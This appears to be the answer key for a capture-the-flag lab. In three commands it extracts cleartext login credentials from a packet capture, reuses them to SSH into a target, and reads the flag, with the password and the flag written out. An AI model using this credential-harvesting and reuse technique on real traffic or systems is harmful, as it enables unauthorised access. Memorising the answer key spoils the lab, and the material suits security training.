# Solution — Lab 02
strings ~/capture.pcap | grep -Ei 'USER|PASS'    # operator / Spr1ng!Water#2026
ssh operator@target                               # same creds reused
cat flag.txt                                      # NEXIS{cl34rt3xt_cr3ds_r3us3d}
